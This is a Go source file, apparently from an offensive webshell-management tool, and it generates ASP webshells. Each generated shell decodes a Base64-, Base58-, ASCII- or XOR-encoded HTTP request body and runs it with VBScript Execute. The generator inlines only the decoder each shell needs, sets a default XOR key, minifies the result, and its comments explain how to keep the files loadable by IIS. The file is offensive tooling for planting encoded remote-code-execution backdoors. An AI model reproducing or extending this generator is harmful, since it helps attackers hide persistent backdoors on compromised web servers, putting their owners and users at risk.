package generator

import (
	"fmt"
	"strings"
)

// ASP 静态编码壳（Base64 / Base58 / ASCII / XOR）。
//
// 壳只做一件事：解码请求体后 Execute。响应由 payload 自己输出，客户端直接读明文，
// 所以壳里没有响应编码器、没有输出捕获、没有 UTF-8 转换。
//
// 每个壳只内联自己需要的解码实现：Base58 壳里没有 Base64/ASCII/XOR 代码。
// XOR 的线上格式是 Base64(XOR(bytes))，Base64 只用于请求解码 —— 这是协议的一部分，
// 不是混入第二个加密器。
//
// 模板必须保持纯 ASCII：IIS 按系统 ANSI 码页读取 .asp，UTF-8 注释会吞行。

const aspCodecPlaceholder = "{{ASP_CODEC_CORE}}"

const aspRuntimeFile = "templates/asp/asp-runtime.vbs.tmpl"

// aspCodecFiles 返回某个静态编码壳需要内联的片段：读 body + 该编码自己的解码器。
func aspCodecFiles(enc Encrypt) ([]string, error) {
	files := []string{aspRuntimeFile}
	switch enc {
	case EncBase64:
		files = append(files, "templates/asp/asp-text.vbs.tmpl", "templates/asp/asp-base64.vbs.tmpl")
	case EncBase58:
		files = append(files, "templates/asp/asp-text.vbs.tmpl", "templates/asp/asp-base58.vbs.tmpl")
	case EncAscii:
		files = append(files, "templates/asp/asp-ascii.vbs.tmpl")
	case EncXOR:
		files = append(files, "templates/asp/asp-base64.vbs.tmpl", "templates/asp/asp-xor.vbs.tmpl")
	default:
		return nil, fmt.Errorf("ASP 不支持加密方式: %s", encDisplay[enc])
	}
	return files, nil
}

func aspGenerate(enc Encrypt, xorPassword string) (string, error) {
	if enc == EncNoneEval {
		return aspNoneEval(), nil
	}
	name := ""
	switch enc {
	case EncBase64:
		name = "asp-base64-shell.asp.tmpl"
	case EncBase58:
		name = "asp-base58-shell.asp.tmpl"
	case EncAscii:
		name = "asp-ascii-shell.asp.tmpl"
	case EncXOR:
		name = "asp-xor-shell.asp.tmpl"
	default:
		return "", fmt.Errorf("ASP 不支持加密方式: %s", encDisplay[enc])
	}
	t, err := requireTemplate("templates/asp/"+name, "请确认 templates/asp 下 ASP 编码壳模板存在且非空")
	if err != nil {
		return "", err
	}
	t, err = injectASPCodecCore(t, enc)
	if err != nil {
		return "", err
	}
	if enc == EncXOR {
		if xorPassword == "" {
			xorPassword = "Aspartame"
		}
		key := xorKeyB64(xorPassword)
		t = strings.ReplaceAll(t, "{{XOR_KEY_B64}}", key)
	}
	if strings.Contains(t, "{{") {
		return "", fmt.Errorf("ASP 模板 %s 仍有未替换占位符", name)
	}
	return minifyASPScript(t), nil
}

// injectASPCodecCore 只注入 enc 对应的片段，避免一个壳带上全部编码器。
func injectASPCodecCore(t string, enc Encrypt) (string, error) {
	if !strings.Contains(t, aspCodecPlaceholder) {
		return t, nil
	}
	files, err := aspCodecFiles(enc)
	if err != nil {
		return "", err
	}
	parts := make([]string, 0, len(files))
	for _, f := range files {
		part, err := requireTemplate(f, "ASP 编码壳缺少模板片段: "+f)
		if err != nil {
			return "", err
		}
		parts = append(parts, strings.TrimRight(part, "\r\n"))
	}
	return strings.ReplaceAll(t, aspCodecPlaceholder, strings.Join(parts, "\n")), nil
}
